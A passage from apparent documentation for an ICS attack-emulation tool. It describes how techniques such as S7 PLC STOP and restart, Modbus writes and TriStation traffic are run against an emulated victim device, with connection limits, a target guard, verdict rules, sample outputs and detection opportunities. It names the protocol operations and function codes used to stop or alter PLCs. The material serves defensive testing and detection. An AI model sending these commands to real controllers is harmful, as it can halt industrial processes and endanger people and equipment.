needs every service answered, on its own port.
- **UDP.** T1692.001-TRISTATION and T1692.001-TRITON have no connection to confirm: the attacker opens its flow with empty datagrams, again until the device has named that very flow, and only then sends the first request. The device answers the attacker's address and that one source port, nothing else, and never a datagram that is not whole.
- **Ports.** 102 (S7 or MMS), 502 (Modbus), 2404 (IEC 104), 20000 (DNP3), 3128 (the proxy), 44818 (EtherNet/IP), 20256 (PCOM), 1502 over UDP (TriStation), 80 (the web pages), 21 and 23 (the SEL logins) and 1883 (MQTT) when the victim's process may bind them (root, or CAP_NET_BIND_SERVICE); otherwise -- or when something else holds them -- the device listens on its fallback, **10102** (S7), **10103** (MMS), **5020** (Modbus), **12404** (IEC 104), **12000** (DNP3), **13128** (the proxy), **14818** (EtherNet/IP), **12256** (PCOM), **11502** over UDP (TriStation), **10080** (web), **10021** (FTP), **10023** (Telnet) or **11883** (MQTT), and says why. The attacker's ICS target guard reaches a Voltron peer only on the service's port or its fallback, and only on the port its dispatch names. Which port is the service's own is the technique's as the hive resolves it, so a technique dispatched by name (`-t "Change Operating Mode (S7comm)"`, or `change_operating_mode_(s7comm)`) is judged as by its ID.
- **Never a vector.** The device serves one connection, or as many as the technique declares, and only from the attacker's IP: any other connection, and one more from the attacker, is closed at once -- nothing read, nothing written -- and recorded (all counted, the first 16 listed; the first 16 logged, then one line in 1000 with the count, so another host's flood does not flood the log). Every read is bounded in bytes and time and every write in time (the responder's limits: a TPKT of at most 4 + 1024 bytes, a Modbus frame of at most 1022, 2000 requests, idle 30 s / 2 s), hostile bytes close the connection (never a panic; fuzzed with every golden exchange's fields changed), and the device ends at a hard deadline (120 s, or 180 s for a technique with several connections or over UDP): its listener and connection go with it on every path, the hive's stop, a Ctrl-C at the victim's client, an abort or the process exiting included.
- **The verdict.** Both ends report their evidence: the victim its device report (where it listened and why on that port, the attacker's address and port as the connection came, each operation served with its count, the state changes, the sources refused), the attacker its record (its local and remote address, the frames sent and answered, the state changes it sent and whether they were put back, the identity it read, its result). **FLOW PROVEN** only when the victim's device saw a connection from the attacker's IP and served it, and the attacker reached the victim's IP on the dispatched port and got a valid answer to every request, on the service's own port (102 for S7, 502 for Modbus, the others under "Ports" above), and the device read as many requests as the attacker sent: a firewall that lets the session open and stops one command, a PLC STOP for example, gives NOT PROVEN, and the reason says which answer was lost, or, when the firewall answered that command itself (with a Modbus exception, say), that the device read fewer; **FLOW PROVEN ON FALLBACK PORT** when all of that held on the device's fallback port (10102, 5020 ...): the path on the service's own port -- the one a segmentation firewall and a port-keyed sensor (Zeek's ICSNPP-S7comm on 102/tcp, Suricata's Modbus detection ports) judge -- was not tested, and the reason says so; otherwise **NOT PROVEN** with the reason (for example "the attacker sent no request: ..." (above), or "the attacker never connected to the victim: ICS connection to Voltron peer 10.0.0.2:102 failed: Connection refused"). When the verdict comes before the victim's report (the attacker never connected, or sent nothing as its connection was not confirmed), the hive stops the victim's device, which still reports what it saw -- the sources it refused included -- and the journal keeps that report. A victim that had lost its connection to the hive at that moment is told to stop when it is back. Each end's first result is kept: a resent one, or a late abort's, changes nothing. An end whose client leaves the hive and does not return within 20 s (45 s after a restart of the hive) gives NOT PROVEN with that reason; one that returns delivers the report it kept, and if the verdict was given without it, the hive gives it again. The dispatch's state follows its verdict (DONE for a proven flow, else FAILED). `voltron run` waits for the verdict and both reports and prints them (exit status 0 only for FLOW PROVEN); the hive logs it; `voltron formed` lists the last ten dispatches with theirs. The journal keeps both results (evidence included -- the endpoints' cleanup removes files only) and the verdict.
- **Both ends must join the hive by its network address.** An ICS dispatch where one end reached the hive over loopback and the other did not is refused (its address on the other's network is unknown). A victim whose client cannot confirm a connection is never dispatched, and no attacker sent to it: it could not say which connection its device accepted, so the hive refuses the dispatch at once ("ICS dispatch refused: the victim client2 (SignalBench <version>) did not register with the 'confirmed-connection' capability: ..."), as it does an attacker's that would not wait for that. An attacker whose client ignores the port the device listens on is refused for one reason more: it would go to the service's own (102, 502) -- to whatever holds that port when the device fell back because 102/502 was taken or could not be bound -- so a client registers with the `ics-dispatch-port` capability, and the hive refuses an ICS dispatch to an attacker without it at once, before the victim is told anything ("ICS dispatch refused: the attacker client1 (SignalBench <version>) did not register with the 'ics-dispatch-port' capability: ... would go to 10.0.0.2:102, to whatever holds that port -- upgrade its client"). Enterprise dispatches to it are unchanged.
- **Ctrl-C (SIGINT), SIGTERM or SIGHUP at a client** cleans up before the client exits (status 130), for every dispatch it runs, ICS or Enterprise, attacker or victim: a victim's device stops at once and still reports ("stopped by a signal to this client ..."), an attacker sends nothing more but the requests that put back what it changed -- the S7 and Modbus techniques of one connection finish their short exchange instead, but T0858-MODBUS does not stop a PLC it has not stopped yet, and T0801-S7 and T0801-MODBUS poll no more --, its log is removed, and the results go to the hive before the process ends. Nothing new starts after the signal: a dispatch that arrives then is reported as "not started (interrupted)". At most 120 seconds are waited.

Example (`voltron run` of T0858-S7, attacker client1 192.0.2.10, victim client2 192.0.2.20):

```
  Attacker client1: Success
    connection 192.0.2.10:54484 -> 192.0.2.20:102, 7 request(s), 7 repl(ies)
    state changes sent: Stop (PLC STOP (P_PROGRAM)), Start (PI P_PROGRAM (warm restart))
    result: Change Operating Mode (S7comm): Voltron peer 192.0.2.20:102 (192.0.2.20:102): RUN (SZL 0x0424 event 0x5144, mode 0x08) -> PLC STOP -> STOP (SZL 0x0424 event 0x510b, mode 0x03) -> PI P_PROGRAM (warm restart) acknowledged -> RUN (SZL 0x0424 event 0x5144, mode 0x08)
  Victim client2: Success
    S7comm device on 192.0.2.20:102 (the standard port 102), for 192.0.2.10
    served 7 request(s) from 192.0.2.10:54484: COTP Connection Request x1, Setup Communication x1, Read SZL 0x0424 x3, PLC STOP x1, PI P_PROGRAM warm restart x1
    state changes: PLC STOP (RUN -> STOP), PI P_PROGRAM warm restart (STOP -> RUN)
    ended: the peer closed the connection, or was idle
  VERDICT: FLOW PROVEN -- client1 192.0.2.10:54484 -> client2 192.0.2.20:102: the victim's device (S7comm) served 7 request(s) from 192.0.2.10:54484 (COTP Connection Request x1, Setup Communication x1, Read SZL 0x0424 x3, PLC STOP x1, PI P_PROGRAM warm restart x1); the attacker got valid answers; both ends saw the same connection
```

The victim's client run without root (no CAP_NET_BIND_SERVICE), so its device listened on 10102 (`voltron run` exits 1):

```
  VERDICT: FLOW PROVEN ON FALLBACK PORT -- client1 192.0.2.10:54084 -> client3 192.0.2.20:10102: the victim's device (S7comm) served 4 request(s) from 192.0.2.10:54084 (COTP Connection Request x1, Setup Communication x1, Read SZL 0x0424 x1, Read SZL 0x0232 x1); the attacker got valid answers; both ends saw the same connection; ON THE FALLBACK PORT 10102 ONLY (the fallback port 10102: 102 may not be bound by this process (no root, no CAP_NET_BIND_SERVICE)): the path on 102/tcp was not tested, and a firewall or a sensor keyed on 102/tcp (Zeek's ICSNPP, Suricata's detection ports) treats 10102 otherwise -- run the victim's client as root or with CAP_NET_BIND_SERVICE, with 102 free
```

And a dispatch that names a second target beside the victim: nothing is dispatched, and `voltron run` exits 1:

```
two targets are named, the victim client2 and 10.0.0.5 (the target_host parameter): nothing was run -- drop --victim or target_host
```

### Detection opportunities

- ICS protocols from a host that is not an engineering station, HMI, historian or SCADA master: TCP 102 (TPKT/COTP/S7comm, or MMS), TCP 502 (Modbus/TCP, UMAS function code 0x5A), TCP 2404 (IEC 104), TCP 20000 (DNP3), TCP 44818 (EtherNet/IP), TCP 20256 (PCOM) and UDP 1502 (TriStation). What each technique with its own section above shows is said there.
- OT network sensors (Claroty, Nozomi Networks, Dragos, Cortex XDR/XSIAM with OT data) decode each function below. Zeek decodes S7comm only with CISA's ICSNPP-S7comm package (stock Zeek has no S7comm analyser), and Suricata has no S7comm parser, so there S7 is matched on its bytes; Zeek's Modbus analyser and Suricata's Modbus parser decode the MBAP header and function code, so UMAS shows as function code 0x5A and its subfunctions are matched on their bytes (`5a <key> <subfunction>`). The functions: SZL identification reads (the PLCScan / nmap s7-info / Snap7 sequence), block listing and upload, Write Var to DB and Q areas, PLC STOP (job 0x29) and PI P_PROGRAM (job 0x28), request download (0x1A) with the CPU-initiated 0x1B/0x1C, PI `_INSE`/`_DELE`; Modbus FC 2B/0E and 0x11 fingerprinting, FC 05/06/0F/10 writes, runs of exception 02 (an address-space scan), UMAS TAKE_PLC_RESERVATION, STOP_PLC and START_PLC.
- On a real CPU: the diagnostic buffer (0x4304 STOP by a PG, 0x4301, 0x1381 restart request, 0x4302) and the program's checksums (SZL 0x0232) record the STOP, restart and download.
